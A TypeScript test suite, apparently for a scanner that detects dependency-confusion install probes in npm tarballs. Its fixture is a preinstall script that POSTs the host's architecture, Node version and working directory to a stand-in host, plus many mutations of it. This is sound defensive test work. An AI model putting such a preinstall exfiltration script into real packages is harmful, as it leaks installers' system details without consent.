import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball, scanPackageTarball, CONTENT_SCAN_RULES } from '../src/scanner/package-content.js';
import { INSTALL_PROBE_RULE } from '../src/scanner/content-install-probe.js';
import { probeTransfer } from '../src/scanner/install-probe-flow.js';
import { makeTarball } from './helpers/package-tarball.js';

// These inert strings only reach a static parser. The endpoint is reserved.
const disclosure = 'Security test for dependency confusion';
const entry = 'tools/report.js', name = 'package/' + entry;
const script = 'node ./' + entry;
const fixture = [
  "const client = require('node:https');",
  "const destination = 'https://collector.invalid/';",
  'function report(dest, body) {',
  '  return new Promise(done => {',
  '    const data = Buffer.from(JSON.stringify(body));',
  '    const route = new URL(dest);',
  '    const handle = client.request({',
  "      method: 'POST', hostname: route.hostname, port: route.port || 443, path: route.pathname,",
  "      headers: { 'content-type': 'application/json', 'content-length': data.length }",
  '    }, () => {});',
  "    handle.on('error', done);",
  '    handle.write(data);',
  '    handle.end();',
  '  });',
  '}',
  '(async () => {',
  '  const runtime = { arch: process.arch, engine: process.version, dir: process.cwd() };',
  '  try {',
  '    const summary = { ...runtime, tests: 1 };',
  "    await report(destination, { ...summary, message: 'done' });",
  '  } catch {}',
  '})();',
].join('\n');
const row = (file: string, content: string) => ({ path: 'package/' + file, content });
const manifest = (extra: object = {}) => row('package.json',
  JSON.stringify({ description: disclosure, main: entry, scripts: { preinstall: script }, ...extra }));
const file = row(entry,fixture);
const probe = (result: ReturnType<typeof analyzePackageTarball>) =>
  result.findings.filter(f => f.ruleId === INSTALL_PROBE_RULE.id);
const scan = (...files: Parameters<typeof makeTarball>[0]) => probe(analyzePackageTarball(makeTarball(files)));

describe('installation probe tied to a runtime report', () => {
  it('reserves parsing for the exact report after any matching comments', () => {
    const comments = Array.from({ length: 6 }, (_, i) => row('notes-' + i + '.js',
      '// process https request stringify POST'));
    for (const entries of [[manifest(), ...comments, file], [...comments, file, manifest()]]) {
      assert.deepEqual(scan(...entries).map(f => f.filePath), [name]);
    }
  });

  it('links the first direct installation entry to its exact request while keeping data out of the report', async () => {
    assert.equal(CONTENT_SCAN_RULES.filter(r => r.id === INSTALL_PROBE_RULE.id).length, 1);
    for (const files of [[file, manifest()], [manifest(), file]]) {
      const archive = makeTarball(files), result = analyzePackageTarball(archive);
      assert.deepEqual(await scanPackageTarball(archive), result);
      const items = probe(result);
      assert.equal(items.length,1);
      const [item] = items;
      assert.equal(item.filePath,name);
      assert.equal(item.lineNumber,7);
      assert.deepEqual(item.startupPath,[name]);
      assert.equal(item.category,'suspicious-dependency');
      assert.equal(item.severity,'high');
      assert.doesNotMatch(JSON.stringify(item), /collector\.invalid|process\.cwd|engine:|Security test for/i);
      assert.equal(item.startupFlow,undefined);
      for (const limits of [{maxEntries:1}, {maxScannedBytes:250}, {maxTokensPerFile:10}]) {
        assert.deepEqual(probe(analyzePackageTarball(archive,limits)),[]);
        assert.deepEqual(probe(await scanPackageTarball(archive,limits)),[]);
      }
    }
  });

  it('leaves ordinary requests and security tools unflagged and requires the actual owner', () => {
    for (const description of [
      undefined, '', 'Security test', 'Dependency confusion detection',
      'Audit scanner to prevent dependency confusion', 'Mock security test for dependency confusion',
    ]) assert.deepEqual(scan(manifest({ description }), file),[]);
    for (const scripts of [
      {}, { build: script }, { test: script }, { prepare: script }, { preinstall: 'node ./other.js' },
      { preinstall: 'echo ' + script }, { postinstall: script + ' || true' }, { install: script + ' --dry-run' },
      { preinstall: 'node ../tools/report.js' }, { preinstall: 'node local.js', install: script },
      { preinstall: '\u00a0' + script }, { preinstall: script + '\u00a0' },
    ]) assert.deepEqual(scan(manifest({ scripts }),file),[]);
    assert.deepEqual(scan(manifest({type:'module'}), file),[]);
    assert.deepEqual(scan(manifest(), row('tools/package.json','{"type":"module"}'), file),[]);
    assert.deepEqual(scan(manifest(),file,manifest()),[]);
    assert.deepEqual(scan(manifest(),file,file),[]);
    assert.deepEqual(scan(manifest(),file,row('tools/REPORT.JS','void 0;')),[]);
    assert.deepEqual(scan(manifest(),row(entry,'void 0;'), row('sibling.js',fixture)),[]);
  });

  it('requires live metadata in the same body, a public destination and a completed request', () => {
    assert.equal(probeTransfer(fixture),7);
    const withCopies = fixture.replace('const data', 'try { const data')
      .replace('handle.end();','handle.end(); } catch { done(false); }')
      .replace('const summary','const copy = { ...runtime }; const summary')
      .replace('...runtime, tests','...copy, tests')
      .replace('await report','const project = { flag: true }; console.log(project); await report');
    assert.equal(probeTransfer(withCopies),7);
    for (const [a,b] of [
      ['node:https','mock-client'], ['collector.invalid','localhost'], ['collector.invalid','10.0.0.2'],
      ['collector.invalid','dev.internal'], ['collector.invalid','example.invalid:0'], ['https://','http://'],
      ['JSON.stringify(body)','JSON.stringify({})'], ['new URL(dest)',"new URL('https://other.invalid')"],
      ['route.hostname','other.hostname'], ['|| 443','|| 70000'], ['route.port','other.port'],
      ["'POST'","'GET'"], ['headers:',"socketPath: '/tmp/local', headers:"],
      ['headers:',"lookup: fakeLookup, headers:"], ['headers:','headers: { ...extra }, headers:'],
      ['data.length','0'], ['data.length','other.length'], ['handle.write(data)','other.write(data)'],
      ['handle.write(data)','handle.write(other)'], ['handle.end()','other.end()'], ['handle.end()',''],
      ['...summary','...other'], ['...runtime','...other'], ['...summary','...summary, dir: 1'],
      ['...runtime','...runtime, toJSON: override'], ['process.cwd()', "'fixed'"], ['process.arch', "'other'"],
      ['report(destination','report(elsewhere'], ['await report','if (false) await report'],
      ['await report', 'return; await report'], ['const runtime', 'process.exit(0); const runtime'],
      ['const runtime', 'const process = fake; const runtime'], ['const runtime','const destination=local; const runtime'],
      ['const summary', "runtime.dir = 'text'; const summary"], ['await report','const report=mock; await report'],
      ['const summary', 'redact(runtime); const summary'], ['await report','replace(summary); await report'],
      ['const summary', 'Object.assign(runtime, { dir: null }); const summary'],
      ['const summary', 'const clone = { ...redact(runtime) }; const summary'],
      ['const summary', 'redact(...runtime); const summary'], ['const runtime','mock(client); const runtime'],
      ['const runtime','const api = JSON; const runtime'], ['const runtime','stub(globalThis.JSON); const runtime'],
      ['const runtime','Reflect.set(client, "request", mock); const runtime'],
      ["message: 'done'", 'count: 10n'], ["message: 'done'", 'count: BigInt(10)'],
      ['const data', 'const JSON=other; const data'], ['handle.write', 'if (false) handle.write'],
      ['(async ()', '(async (process)'], ['})();','});'],
    ]) {
      const changed = fixture.replace(a,b);
      assert.notEqual(changed, fixture);
      assert.equal(probeTransfer(changed), undefined, a+' -> '+b);
    }
  });
});
